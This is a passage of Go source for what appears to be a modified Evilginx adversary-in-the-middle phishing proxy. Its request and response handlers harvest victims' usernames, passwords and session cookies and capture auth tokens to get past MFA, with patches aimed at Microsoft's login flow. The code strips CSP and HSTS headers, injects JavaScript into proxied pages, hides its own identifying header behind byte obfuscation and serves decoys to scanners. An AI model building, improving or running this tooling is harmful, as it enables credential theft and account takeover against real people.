										log.Error("database: %v", err)
									}
								}
							}

							if pl.password.tp == "json" {
								pm := pl.password.search.FindStringSubmatch(string(body))
								if pm != nil && len(pm) > 1 {
									p.setSessionPassword(ps.SessionId, pm[1])
									log.Success("[%d] Password: [%s]", ps.Index, pm[1])
									if err := p.db.SetSessionPassword(ps.SessionId, pm[1]); err != nil {
										log.Error("database: %v", err)
									}
								}
							}

							for _, cp := range pl.custom {
								if cp.tp == "json" {
									cm := cp.search.FindStringSubmatch(string(body))
									if cm != nil && len(cm) > 1 {
										p.setSessionCustom(ps.SessionId, cp.key_s, cm[1])
										log.Success("[%d] Custom: [%s] = [%s]", ps.Index, cp.key_s, cm[1])
										if err := p.db.SetSessionCustom(ps.SessionId, cp.key_s, cm[1]); err != nil {
											log.Error("database: %v", err)
										}
									}
								}
							}

							for _, fp := range pl.forcePost {
								if fp.path.MatchString(req.URL.Path) {
									log.Debug("force_post: url matched: %s", req.URL.Path)
									ok_search := false
									if len(fp.search) > 0 {
										k_matched := len(fp.search)
										for _, fp_s := range fp.search {
											matches := fp_s.key.FindAllString(string(body), -1)
											for _, match := range matches {
												if fp_s.search.MatchString(match) {
													if k_matched > 0 {
														k_matched -= 1
													}
													log.Debug("force_post: [%d] matched - %s", k_matched, match)
													break
												}
											}
										}
										if k_matched == 0 {
											ok_search = true
										}
									} else {
										ok_search = true
									}
									if ok_search {
										for _, fp_f := range fp.force {
											body, err = SetJSONVariable(body, fp_f.key, fp_f.value, fp_f.as_bool)
											if err != nil {
												log.Debug("force_post: got error: %s", err)
											}
											log.Debug("force_post: updated body parameter: %s : %s", fp_f.key, fp_f.value)
										}
									}
									req.ContentLength = int64(len(body))
									log.Debug("force_post: body: %s len:%d", body, len(body))
								}
							}

						} else if formCtypeRe.MatchString(contentType) {

							if req.ParseForm() == nil && req.PostForm != nil && len(req.PostForm) > 0 {
								log.Debug("POST: %s", req.URL.Path)

								for k, v := range req.PostForm {

									if pl.username.key != nil && pl.username.search != nil && pl.username.key.MatchString(k) {
										um := pl.username.search.FindStringSubmatch(v[0])
										if um != nil && len(um) > 1 {
											p.setSessionUsername(ps.SessionId, um[1])
											log.Success("[%d] Username: [%s]", ps.Index, um[1])
											if err := p.db.SetSessionUsername(ps.SessionId, um[1]); err != nil {
												log.Error("database: %v", err)
											}
										}
									}
									if pl.password.key != nil && pl.password.search != nil && pl.password.key.MatchString(k) {
										pm := pl.password.search.FindStringSubmatch(v[0])
										if pm != nil && len(pm) > 1 {
											p.setSessionPassword(ps.SessionId, pm[1])
											log.Success("[%d] Password: [%s]", ps.Index, pm[1])
											if err := p.db.SetSessionPassword(ps.SessionId, pm[1]); err != nil {
												log.Error("database: %v", err)
											}
										}
									}
									for _, cp := range pl.custom {
										if cp.key != nil && cp.search != nil && cp.key.MatchString(k) {
											cm := cp.search.FindStringSubmatch(v[0])
											if cm != nil && len(cm) > 1 {
												p.setSessionCustom(ps.SessionId, cp.key_s, cm[1])
												log.Success("[%d] Custom: [%s] = [%s]", ps.Index, cp.key_s, cm[1])
												if err := p.db.SetSessionCustom(ps.SessionId, cp.key_s, cm[1]); err != nil {
													log.Error("database: %v", err)
												}
											}
										}
									}
								}

								for k, v := range req.PostForm {
									for i, vv := range v {
										req.PostForm[k][i] = string(p.patchUrls(pl, []byte(vv), CONVERT_TO_ORIGINAL_URLS))
									}
								}

								for k, v := range req.PostForm {
									if len(v) > 0 {
										log.Debug("POST %s = %s", k, v[0])
									}
								}

								body = []byte(req.PostForm.Encode())
								req.ContentLength = int64(len(body))

								for _, fp := range pl.forcePost {
									if fp.path.MatchString(req.URL.Path) {
										log.Debug("force_post: url matched: %s", req.URL.Path)
										ok_search := false
										if len(fp.search) > 0 {
											k_matched := len(fp.search)
											for _, fp_s := range fp.search {
												for k, v := range req.PostForm {
													if fp_s.key.MatchString(k) && fp_s.search.MatchString(v[0]) {
														if k_matched > 0 {
															k_matched -= 1
														}
														log.Debug("force_post: [%d] matched - %s = %s", k_matched, k, v[0])
														break
													}
												}
											}
											if k_matched == 0 {
												ok_search = true
											}
										} else {
											ok_search = true
										}

										if ok_search {
											for _, fp_f := range fp.force {
												req.PostForm.Set(fp_f.key, fp_f.value)
											}
											body = []byte(req.PostForm.Encode())
											req.ContentLength = int64(len(body))
											log.Debug("force_post: body: %s len:%d", body, len(body))
										}
									}
								}

							}

						}
						req.Body = ioutil.NopCloser(bytes.NewBuffer([]byte(body)))
					}
				}

				if pl != nil {
					if r_host, ok := p.replaceHostWithOriginal(req.Host); ok {
						for _, ic := range pl.intercept {
							if ic.domain == r_host && ic.path.MatchString(req.URL.Path) {
								return p.interceptRequest(req, ic.http_status, ic.body, ic.mime)
							}
						}
					}
				}

				if pl != nil && len(pl.authUrls) > 0 && ps.SessionId != "" {
					s, ok := p.getSession(ps.SessionId)
					if ok && !s.IsFinished() {
						for _, au := range pl.authUrls {
							// [FIX 1] do NOT mark the session finished on a bare
							// /common/SAS request — it fires before MFA completes
							// and redirecting there drops the user to redirect_url
							// before ESTSAUTH is issued. Only the deeper
							// /common/SAS/ProcessAuth path is a true post-auth
							// signal.
							if req.URL.Path == "/common/SAS" {
								continue
							}
							if au.MatchString(req.URL.Path) {
								s.Finish(true)
								break
							}
						}
					}
				}
			}

			// --- per-phishlet custom UA, then global EVILGINX_UA fallback ---
			if pl != nil && pl.customUa != "" {
				req.Header.Set("User-Agent", pl.customUa)
			} else if ua := os.Getenv("EVILGINX_UA"); ua != "" {
				req.Header.Set("User-Agent", ua)
			}
			for k := range req.Header {
				lk := strings.ToLower(k)
				if strings.HasPrefix(lk, "sec-ch-") {
					req.Header.Del(k)
				}
			}
			req.Header.Del("X-Forwarded-For")
			req.Header.Del("X-Forwarded-Host")
			req.Header.Del("X-Forwarded-Proto")
			req.Header.Del("X-Real-IP")
			// [FIX 1] strip the client IP forwarding headers after consuming
			// them so they don't leak to the upstream identity provider.
			req.Header.Del("CF-Connecting-IP")
			req.Header.Del("X-Client-IP")
			req.Header.Del("True-Client-IP")
			req.Header.Del("Client-IP")
			req.Header.Del("Via")
			req.Header.Del("X-GoProxy")
			req.Header.Del("Proxy-Connection")
			req.Header.Del(string([]byte{0x58, 0x2d, 0x45, 0x76, 0x69, 0x6c, 0x67, 0x69, 0x6e, 0x78}))
			return req, nil
		})

	p.Proxy.OnResponse().
		DoFunc(func(resp *http.Response, ctx *goproxy.ProxyCtx) *http.Response {
			if resp == nil {
				return nil
			}

			// [FIX 7] unchecked type assertion could panic on connect/error
			// paths where OnRequest never ran.
			ps, ok := ctx.UserData.(*ProxySession)
			if !ok {
				return resp
			}

			ck := &http.Cookie{}
			if ps.SessionId != "" {
				if ps.Created {
					ck = &http.Cookie{
						Name:    getSessionCookieName(ps.PhishletName, p.cookieName),
						Value:   ps.SessionId,
						Path:    "/",
						Domain:  p.cfg.GetBaseDomain(),
						Expires: time.Now().Add(60 * time.Minute),
					}
				}
			}

			allow_origin := resp.Header.Get("Access-Control-Allow-Origin")
			if allow_origin != "" && allow_origin != "*" {
				if u, err := url.Parse(allow_origin); err == nil {
					if o_host, ok := p.replaceHostWithPhished(u.Host); ok {
						resp.Header.Set("Access-Control-Allow-Origin", u.Scheme+"://"+o_host)
					}
				} else {
					log.Warning("can't parse URL from 'Access-Control-Allow-Origin' header: %s", allow_origin)
				}
				resp.Header.Set("Access-Control-Allow-Credentials", "true")
			}
			var rm_headers = []string{
				"Content-Security-Policy",
				"Content-Security-Policy-Report-Only",
				"Strict-Transport-Security",
				"X-XSS-Protection",
				"X-Content-Type-Options",
				"X-Frame-Options",
				"X-Forwarded-For",
				"X-Forwarded-Host",
				"X-Forwarded-Proto",
				"X-Real-IP",
				"Via",
				"X-GoProxy",
				"Proxy-Connection",
			}
			for _, hdr := range rm_headers {
				resp.Header.Del(hdr)
			}

			redirect_set := false
			if s, ok := p.getSession(ps.SessionId); ok {
				if s.GetRedirectURL() != "" {
					redirect_set = true
				}
			}

			req_hostname := strings.ToLower(resp.Request.Host)

			// [FIX 3] resp.Location() returns u.Host including :port when present.
			// replaceHostWithPhished now strips the port before matching and
			// reattaches it, so https://orig.com:443/xxx rewrites correctly.
			r_url, err := resp.Location()
			if err == nil {
				if r_host, ok := p.replaceHostWithPhished(r_url.Host); ok {
					r_url.Host = r_host
					resp.Header.Set("Location", r_url.String())
				}
			}

			pl := p.getPhishletByOrigHost(req_hostname)
			var auth_tokens map[string][]*CookieAuthToken
			if pl != nil {
				auth_tokens = pl.cookieAuthTokens
			}
			is_cookie_auth := false
			is_body_auth := false
			is_http_auth := false
			cookies := resp.Cookies()
			resp.Header.Del("Set-Cookie")
			for _, ck := range cookies {
				if ck.Secure {
					ck.SameSite = http.SameSiteNoneMode
				}

				if len(ck.RawExpires) > 0 && ck.Expires.IsZero() {
					exptime, err := time.Parse(time.RFC850, ck.RawExpires)
					if err != nil {
						exptime, err = time.Parse(time.ANSIC, ck.RawExpires)
						if err != nil {
							exptime, err = time.Parse("Monday, 02-Jan-2006 15:04:05 MST", ck.RawExpires)
						}
					}
					ck.Expires = exptime
				}

				if pl != nil && ps.SessionId != "" {
					c_domain := ck.Domain
					if c_domain == "" {
						c_domain = req_hostname
					} else {
						if c_domain[0] != '.' {
							c_domain = "." + c_domain
						}
					}
					log.Debug("%s: %s = %s", c_domain, ck.Name, ck.Value)
					at := pl.getAuthToken(c_domain, ck.Name)
					if at != nil {
						s, ok := p.getSession(ps.SessionId)
						if ok && s.NeedsCookieCapture() {
							if ck.Value != "" && (at.always || ck.Expires.IsZero() || time.Now().Before(ck.Expires)) {
								log.Debug("session: %s: %s = %s", c_domain, ck.Name, ck.Value)
								s.AddCookieAuthToken(c_domain, ck.Name, ck.Value, ck.Path, ck.HttpOnly, ck.Expires)
							}
						}
					}
				}

				ck.Domain, _ = p.replaceHostWithPhished(ck.Domain)
				resp.Header.Add("Set-Cookie", ck.String())
			}
			if ck.String() != "" {
				// [FIX 15] pass the session cookie domain through the phish-host
				// rewriter so the cookie scopes to the phish base domain even
				// when it is itself a phish host.
				ck.Domain, _ = p.replaceHostWithPhished(ck.Domain)
				resp.Header.Add("Set-Cookie", ck.String())
			}

			body, err := ioutil.ReadAll(resp.Body)

			if pl != nil {
				if s, ok := p.getSession(ps.SessionId); ok {
					for k, v := range pl.bodyAuthTokens {
						if !s.HasBodyToken(k) {
							if req_hostname == v.domain && v.path.MatchString(resp.Request.URL.Path) {
								token_re := v.search.FindStringSubmatch(string(body))
								if token_re != nil && len(token_re) >= 2 {
									s.SetBodyToken(k, token_re[1])
								}
							}
						}
					}

					for k, v := range pl.httpAuthTokens {
						if !s.HasHttpToken(k) {
							hv := resp.Request.Header.Get(v.header)
							if hv != "" {
								s.SetHttpToken(k, hv)
							}
						}
					}
				}

				if len(pl.authUrls) == 0 {
					if s, ok := p.getSession(ps.SessionId); ok {
						is_cookie_auth = s.AllCookieAuthTokensCaptured(auth_tokens)
						if len(pl.bodyAuthTokens) == s.BodyTokenCount() {
							is_body_auth = true
						}
						if len(pl.httpAuthTokens) == s.HttpTokenCount() {
							is_http_auth = true
						}
					}
				}
			}

			// [FIX 6] Only treat the session as fully authorised if the
			// phishlet actually requires some token to be captured. With no
			// authUrls and no token config, the three flags are vacuously true
			// on the first response and would mark the session done immediately.
			has_token_requirement := len(auth_tokens) > 0 || (pl != nil && (len(pl.bodyAuthTokens) > 0 || len(pl.httpAuthTokens) > 0))
			if has_token_requirement && is_cookie_auth && is_body_auth && is_http_auth {
				if s, ok := p.getSession(ps.SessionId); ok {
					if !s.IsFinished() {
						log.Success("[%d] all authorization tokens intercepted!", ps.Index)

						if err := p.db.SetSessionCookieTokens(ps.SessionId, s.CookieTokens); err != nil {
							log.Error("database: %v", err)
						}
						if err := p.db.SetSessionBodyTokens(ps.SessionId, s.BodyTokens); err != nil {
							log.Error("database: %v", err)
						}
						if err := p.db.SetSessionHttpTokens(ps.SessionId, s.HttpTokens); err != nil {
							log.Error("database: %v", err)
						}
						s.Finish(false)

						if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
							rid, ok := s.Params["rid"]
							if ok && rid != "" {
								p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS())
								err = p.gophish.ReportCredentialsSubmitted(rid, s.RemoteAddr, s.UserAgent)
								if err != nil {
									log.Error("gophish: %s", err)
								}
							}
						}
					}
				}
			}

			mime := strings.Split(resp.Header.Get("Content-type"), ";")[0]
			if err == nil {
				// [FIX 8] the original code looped every enabled phishlet and
				// re-ran removeObfuscatedDots per phishlet. Scope to the
				// matched phishlet (pl) and run the dot cleanup exactly once.
				if pl != nil {
					if sfs, ok := pl.subfilters[req_hostname]; ok {
						for _, sf := range sfs {
							var param_ok bool = true
							if s, ok := p.getSession(ps.SessionId); ok {
								// s.Params is populated by extractParams before the
								// session is added to the map, and never mutated
								// after — so this read is safe without Session.mu.
								var params []string
								for k := range s.Params {
									params = append(params, k)
								}
								if len(sf.with_params) > 0 {
									param_ok = false
									for _, param := range sf.with_params {
										if stringExists(param, params) {
											param_ok = true
											break
										}
									}
								}
							}
							if stringExists(mime, sf.mime) && (!sf.redirect_only || sf.redirect_only && redirect_set) && param_ok {
								re_s := sf.regexp
								replace_s := sf.replace
								phish_hostname, _ := p.replaceHostWithPhished(combineHost(sf.subdomain, sf.domain))
								phish_sub, _ := p.getPhishSub(phish_hostname)

								re_s = strings.Replace(re_s, "{hostname}", regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain)), -1)
								re_s = strings.Replace(re_s, "{subdomain}", regexp.QuoteMeta(sf.subdomain), -1)
								re_s = strings.Replace(re_s, "{domain}", regexp.QuoteMeta(sf.domain), -1)
								re_s = strings.Replace(re_s, "{basedomain}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
								re_s = strings.Replace(re_s, "{hostname_regexp}", regexp.QuoteMeta(regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain))), -1)
								re_s = strings.Replace(re_s, "{subdomain_regexp}", regexp.QuoteMeta(sf.subdomain), -1)
								re_s = strings.Replace(re_s, "{domain_regexp}", regexp.QuoteMeta(sf.domain), -1)
								re_s = strings.Replace(re_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
								replace_s = strings.Replace(replace_s, "{hostname}", phish_hostname, -1)
								replace_s = strings.Replace(replace_s, "{orig_hostname}", obfuscateDots(combineHost(sf.subdomain, sf.domain)), -1)
								replace_s = strings.Replace(replace_s, "{orig_domain}", obfuscateDots(sf.domain), -1)
								replace_s = strings.Replace(replace_s, "{subdomain}", phish_sub, -1)
								replace_s = strings.Replace(replace_s, "{basedomain}", p.cfg.GetBaseDomain(), -1)
								replace_s = strings.Replace(replace_s, "{hostname_regexp}", regexp.QuoteMeta(phish_hostname), -1)
								replace_s = strings.Replace(replace_s, "{subdomain_regexp}", regexp.QuoteMeta(phish_sub), -1)
								replace_s = strings.Replace(replace_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
								phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
								if ok {
									replace_s = strings.Replace(replace_s, "{domain}", phishDomain, -1)
									replace_s = strings.Replace(replace_s, "{domain_regexp}", regexp.QuoteMeta(phishDomain), -1)
								}

								if re, err := regexp.Compile(re_s); err == nil {
									body = []byte(re.ReplaceAllString(string(body), replace_s))
								} else {
									log.Error("regexp failed to compile: `%s`", sf.regexp)
								}
							}
						}
					}

					if stringExists(mime, p.auto_filter_mimes) {
						for _, ph := range pl.proxyHosts {
							if req_hostname == combineHost(ph.orig_subdomain, ph.domain) {
								if ph.auto_filter {
									body = p.patchUrls(pl, body, CONVERT_TO_PHISHING_URLS)
								}
							}
						}
					}
				}
				// [FIX 8] run the dot cleanup once per response, not per phishlet.
				body = []byte(removeObfuscatedDots(string(body)))

				// Tier 2: URL rewriting and HTML obfuscation
				if pl != nil && p.cfg.GetRewriteUrls() && stringExists(mime, []string{"text/html", "application/json"}) {
					body = p.rewriteURLs(pl, body)
				}
				if p.cfg.GetObfuscationHTML() && stringExists(mime, []string{"text/html"}) {
					body = obfuscateHTML(body)
				}

				if stringExists(mime, []string{"text/html"}) {

					if pl != nil && ps.SessionId != "" {
						if s, ok := p.getSession(ps.SessionId); ok {
							if l := s.GetPhishLure(); l != nil {
								body = p.injectOgHeaders(l, body)
							}

							// s.Params is read-only after session creation — see
							// the comment in the subfilter block above.
							js_params := &s.Params
							js_id, _, err := pl.GetScriptInject(req_hostname, resp.Request.URL.Path, js_params)
							if err == nil {
								body = p.injectJavascriptIntoBody(body, "", fmt.Sprintf("/s/%s/%s.js", s.Id, js_id))
							}

							log.Debug("js_inject: injected redirect script for session: %s", s.Id)
							body = p.injectJavascriptIntoBody(body, "", fmt.Sprintf("/s/%s.js", s.Id))
						}
					}
				}

				resp.Body = ioutil.NopCloser(bytes.NewBuffer([]byte(body)))

				// [FIX 3] Content-Length must track the modified body length or
				// the client sees a truncated/trailing garbage response.
				if resp.Header.Get("Content-Length") != "" {
					resp.Header.Set("Content-Length", strconv.Itoa(len(body)))
				}
			} else {
				// ReadAll failed — restore whatever was read so the client doesn't get an empty body
				resp.Body = ioutil.NopCloser(bytes.NewBuffer(body))
			}

			if pl != nil && len(pl.authUrls) > 0 && ps.SessionId != "" {
				if s, ok := p.getSession(ps.SessionId); ok && s.IsFinished() {
					for _, au := range pl.authUrls {
						if au.MatchString(resp.Request.URL.Path) {
							err := p.db.SetSessionCookieTokens(ps.SessionId, s.CookieTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							err = p.db.SetSessionBodyTokens(ps.SessionId, s.BodyTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							err = p.db.SetSessionHttpTokens(ps.SessionId, s.HttpTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							if err == nil {
								log.Success("[%d] detected authorization URL - tokens intercepted: %s", ps.Index, resp.Request.URL.Path)
							}

							if p.cfg.GetGoPhishAdminUrl() != "" && p.cfg.GetGoPhishApiKey() != "" {
								rid, ok := s.Params["rid"]
								if ok && rid != "" {
									p.gophish.Setup(p.cfg.GetGoPhishAdminUrl(), p.cfg.GetGoPhishApiKey(), p.cfg.GetGoPhishInsecureTLS())
									err = p.gophish.ReportCredentialsSubmitted(rid, s.RemoteAddr, s.UserAgent)
									if err != nil {
										log.Error("gophish: %s", err)
									}
								}
							}
							break
						}
					}
				}
			}

			// [FIX 16] include application/xhtml+xml in the cache-control mime set.
			if stringExists(mime, []string{"text/html", "application/xhtml+xml"}) {
				if resp.Header.Get("Cache-Control") == "" {
					resp.Header.Set("Cache-Control", "no-cache, no-store")
				}
			}

			if pl != nil && ps.SessionId != "" {
				if s, ok := p.getSession(ps.SessionId); ok && s.IsFinished() {
					if rurl := s.GetRedirectURL(); rurl != "" && s.ClaimRedirect() {
						if stringExists(mime, []string{"text/html"}) && resp.StatusCode == 200 && len(body) > 0 && (strings.Index(string(body), "</head>") >= 0 || strings.Index(string(body), "</body>") >= 0) {
							log.Important("[%d] redirecting to URL: %s (%d)", ps.Index, rurl, s.GetRedirectCount())

							_, resp := p.javascriptRedirect(resp.Request, rurl)
							return resp
						}
					}
				}
			}

			return resp
		})

	goproxy.OkConnect = &goproxy.ConnectAction{Action: goproxy.ConnectAccept, TLSConfig: p.TLSConfigFromCA()}
	goproxy.MitmConnect = &goproxy.ConnectAction{Action: goproxy.ConnectMitm, TLSConfig: p.TLSConfigFromCA()}
	goproxy.HTTPMitmConnect = &goproxy.ConnectAction{Action: goproxy.ConnectHTTPMitm, TLSConfig: p.TLSConfigFromCA()}
	goproxy.RejectConnect = &goproxy.ConnectAction{Action: goproxy.ConnectReject, TLSConfig: p.TLSConfigFromCA()}

	return p, nil
}

func (p *HttpProxy) waitForRedirectUrl(session_id string) (string, bool) {
	// [FIX 9] ticker was never stopped; defer it so the goroutine doesn't
	// leak a ticker per waiting request.
	// [FIX 3] DoneSignal is never nilled by Session.Finish, so a concurrent
	// Finish between the IsFinished check and the select still wakes this
	// goroutine immediately (closed channel) instead of blocking for the full
	// 30s ticker interval. Previously s.DoneSignal could be read as nil right
	// after Finish nilled it, and receiving from a nil channel blocks forever.
	s, ok := p.getSession(session_id)
	if ok {
		if s.IsFinished() {
			return s.GetRedirectURL(), true
		}
		sig := s.DoneSignal
		if sig == nil {
			return s.GetRedirectURL(), true
		}
		ticker := time.NewTicker(30 * time.Second)
		defer ticker.Stop()
		select {
		case <-ticker.C:
			return "", false
		case <-sig:
			return s.GetRedirectURL(), true
		}
	}
	return "", false
}

func (p *HttpProxy) blockRequest(req *http.Request) (*http.Request, *http.Response) {
	// Tier 2: serve decoy website when botguard is enabled
	if p.cfg.GetBotguard() {
		return p.serveDecoy(req)
	}

	// [LOCK] use the mutex-protected getters instead of PhishletConfig(...).UnauthUrl
	// and general.UnauthUrl — those were direct field reads after PhishletConfig's
	// auto-create, which both raced the map and read a struct field with no lock.
	var redirect_url string
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		if u, ok := p.cfg.GetSiteUnauthUrl(pl.Name); ok {
			redirect_url = u
		}
	}
	if redirect_url == "" {
		redirect_url = p.cfg.GetGeneralUnauthUrl()
	}

	if redirect_url != "" {
		return p.javascriptRedirect(req, redirect_url)
	} else {
		resp := goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
		if resp != nil {
			return req, resp
		}
	}
	return req, nil
}

func (p *HttpProxy) trackerImage(req *http.Request) (*http.Request, *http.Response) {
	resp := goproxy.NewResponse(req, "image/png", http.StatusOK, "")
	if resp != nil {
		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) interceptRequest(req *http.Request, http_status int, body string, mime string) (*http.Request, *http.Response) {
	if mime == "" {
		mime = "text/plain"
	}
	resp := goproxy.NewResponse(req, mime, http_status, body)
	if resp != nil {
		origin := req.Header.Get("Origin")
		if origin != "" {
			resp.Header.Set("Access-Control-Allow-Origin", origin)
		}
		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) javascriptRedirect(req *http.Request, rurl string) (*http.Request, *http.Response) {
	// [FIX] escape the URL for JS string-literal context via JSON string
	// encoding. The old interpolation (%s into location.replace('%s')) let a
	// single-quote in the URL break out of the literal and inject JS. A
	// javascript: URL would also still execute. Escaping via strconv.Quote
	// produces a valid JS string literal (double-quoted, backslash-escaped).
	q := strconv.Quote(rurl)
	body := fmt.Sprintf("<!doctype html><html><head><meta charset=\"utf-8\"><meta name=\"referrer\" content=\"no-referrer\"><meta http-equiv=\"refresh\" content=\"0;url=%s\"><title></title></head><body><script>location.replace(%s);</script></body></html>", rurl, q)
	resp := goproxy.NewResponse(req, "text/html", http.StatusOK, body)
	if resp != nil {
		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) injectJavascriptIntoBody(body []byte, script string, src_url string) []byte {
	// [FIX 6] hoisted regexes
	m_nonce := jsNonceRe.FindStringSubmatch(string(body))
	js_nonce := ""
	if m_nonce != nil {
		js_nonce = " nonce=\"" + m_nonce[1] + "\""
	}
	var d_inject string
	if script != "" {
		script = obfuscateJS(script, p.cfg.GetObfuscationJS())
		d_inject = "<script" + js_nonce + ">" + script + "</script>\n${1}"
	} else if src_url != "" {
		d_inject = "<script" + js_nonce + " type=\"application/javascript\" src=\"" + src_url + "\"></script>\n${1}"
	} else {
		return body
	}
	ret := []byte(bodyCloseRe.ReplaceAllString(string(body), d_inject))
	return ret
}

func (p *HttpProxy) isForwarderUrl(u *url.URL) bool {
	vals := u.Query()
	for _, v := range vals {
		dec, err := base64.RawURLEncoding.DecodeString(v[0])
		if err == nil && len(dec) == 5 {
			var crc byte = 0
			for _, b := range dec[1:] {
				crc += b
			}
			if crc == dec[0] {
				return true
			}
		}
	}
	return false
}

func (p *HttpProxy) extractParams(session *Session, u *url.URL) bool {
	var ret bool = false
	vals := u.Query()

	var enc_key string

	for _, v := range vals {
		if len(v[0]) > 8 {
			enc_key = v[0][:8]
			enc_vals, err := base64.RawURLEncoding.DecodeString(v[0][8:])
			if err == nil {
				// [FIX 10] guard against len(enc_vals) < 1 to prevent a
				// negative-length make() panic on malformed input.
				if len(enc_vals) < 1 {
					log.Debug("extractParams: decoded value too short")
					continue
				}
				dec_params := make([]byte, len(enc_vals)-1)

				var crc byte = enc_vals[0]
				c, _ := rc4.NewCipher([]byte(enc_key))
				c.XORKeyStream(dec_params, enc_vals[1:])

				var crc_chk byte
				for _, c := range dec_params {
					crc_chk += byte(c)
				}

				if crc == crc_chk {
					params, err := url.ParseQuery(string(dec_params))
					if err == nil {
						for kk, vv := range params {
							log.Debug("param: %s='%s'", kk, vv[0])

							// [FIX 4] SetParam takes Session.mu. Called before
							// the session is added to the map, so this is the
							// only write path for Params.
							session.SetParam(kk, vv[0])
						}
						ret = true
						break
					}
				} else {
					log.Warning("lure parameter checksum doesn't match - the phishing url may be corrupted: %s", v[0])
				}
			} else {
				log.Debug("extractParams: %s", err)
			}
		}
	}
	return ret
}

func (p *HttpProxy) replaceHtmlParams(body string, lure_url string, params *map[string]string) string {

	t := make([]byte, 5)
	// [FIX 13] rand.Read errors were ignored; a failed RNG silently produces
	// all-zero bytes. Log and continue with whatever was returned.
	if _, err := rand.Read(t[1:]); err != nil {
		log.Error("rand.Read: %v", err)
	}
	var crc byte = 0
	for _, b := range t[1:] {
		crc += b
	}
	t[0] = crc
	fwd_param := base64.RawURLEncoding.EncodeToString(t)

	lure_url += "?" + strings.ToLower(GenRandomString(1)) + "=" + fwd_param

	for k, v := range *params {
		key := "{" + k + "}"
		body = strings.Replace(body, key, html.EscapeString(v), -1)
	}
	var js_url string
	n := 0
	for n < len(lure_url) {
		t := make([]byte, 1)
		if _, err := rand.Read(t); err != nil {
			log.Error("rand.Read: %v", err)
		}
		rn := int(t[0])%3 + 1

		if rn+n > len(lure_url) {
			rn = len(lure_url) - n
		}

		if n > 0 {
			js_url += " + "
		}
		js_url += "'" + lure_url[n:n+rn] + "'"

		n += rn
	}

	body = strings.Replace(body, "{lure_url_html}", lure_url, -1)
	body = strings.Replace(body, "{lure_url_js}", js_url, -1)

	return body
}

func (p *HttpProxy) patchUrls(pl *Phishlet, body []byte, c_type int) []byte {
	re_url := MATCH_URL_REGEXP
	re_ns_url := MATCH_URL_REGEXP_WITHOUT_SCHEME

	if phishDomain, ok := p.cfg.GetSiteDomain(pl.Name); ok {
		var sub_map map[string]string = make(map[string]string)
		var hosts []string
		for _, ph := range pl.proxyHosts {
			var h string
			if c_type == CONVERT_TO_ORIGINAL_URLS {
				h = combineHost(ph.phish_subdomain, phishDomain)
				sub_map[h] = combineHost(ph.orig_subdomain, ph.domain)
			} else {
				h = combineHost(ph.orig_subdomain, ph.domain)
				sub_map[h] = combineHost(ph.phish_subdomain, phishDomain)
			}
			hosts = append(hosts, h)
		}
		sort.Slice(hosts, func(i, j int) bool {
			return len(hosts[i]) > len(hosts[j])
		})

		body = []byte(re_url.ReplaceAllStringFunc(string(body), func(s_url string) string {
			u, err := url.Parse(s_url)
			if err == nil {
				for _, h := range hosts {
					if strings.ToLower(u.Host) == h {
						s_url = strings.Replace(s_url, u.Host, sub_map[h], 1)
						break
					}
				}
			}
			return s_url
		}))
		body = []byte(re_ns_url.ReplaceAllStringFunc(string(body), func(s_url string) string {
			for _, h := range hosts {
				if strings.Contains(s_url, h) && !strings.Contains(s_url, sub_map[h]) {
					s_url = strings.Replace(s_url, h, sub_map[h], 1)
					break
				}
			}
			return s_url
		}))
	}
	return body
}

func (p *HttpProxy) TLSConfigFromCA() func(host string, ctx *goproxy.ProxyCtx) (*tls.Config, error) {
	return func(host string, ctx *goproxy.ProxyCtx) (c *tls.Config, err error) {
		// [FIX 11] SplitN(":", 2) broke on IPv6 hosts; use net.SplitHostPort
		// with a fallback for the portless case.
		hostname := host
		port := 443
		if h, p_str, err := net.SplitHostPort(host); err == nil {
			hostname = h
			if pv, err := strconv.Atoi(p_str); err == nil {
				port = pv
			}
		}

		tls_cfg := &tls.Config{}
		if !p.developer {

			tls_cfg.GetCertificate = p.crt_db.magic.GetCertificate
			tls_cfg.NextProtos = []string{"http/1.1", tlsalpn01.ACMETLS1Protocol}

			return tls_cfg, nil
		} else {
			var ok bool
			phish_host := ""
			if !p.cfg.IsLureHostnameValid(hostname) {
				phish_host, ok = p.replaceHostWithPhished(hostname)
				if !ok {
					log.Debug("phishing hostname not found: %s", hostname)
					return nil, fmt.Errorf("phishing hostname not found")
				}
			}

			cert, err := p.crt_db.getSelfSignedCertificate(hostname, phish_host, port)
			if err != nil {
				log.Error("http_proxy: %s", err)
				return nil, err
			}
			// [FIX 17] InsecureSkipVerify is a client-side field; meaningless
			// on a server-side TLS config. Removed.
			return &tls.Config{
				Certificates: []tls.Certificate{*cert},
			}, nil
		}
	}
}

func (p *HttpProxy) setSessionUsername(sid string, username string) {
	if sid == "" {
		return
	}
	if s, ok := p.getSession(sid); ok {
		s.SetUsername(username)
	}
}

func (p *HttpProxy) setSessionPassword(sid string, password string) {
	if sid == "" {
		return
	}
	if s, ok := p.getSession(sid); ok {
		s.SetPassword(password)
	}
}

func (p *HttpProxy) setSessionCustom(sid string, name string, value string) {
	if sid == "" {
		return
	}
	if s, ok := p.getSession(sid); ok {
		s.SetCustom(name, value)
	}
}

func (p *HttpProxy) httpsWorker() {
	var err error

	p.sniListener, err = net.Listen("tcp", p.Server.Addr)
	if err != nil {
		log.Fatal("%s", err)
		return
	}

	atomic.StoreInt32(&p.isRunning, 1)
	for atomic.LoadInt32(&p.isRunning) == 1 {
		c, err := p.sniListener.Accept()
		if err != nil {
			log.Error("Error accepting connection: %s", err)
			continue
		}

		go func(c net.Conn) {
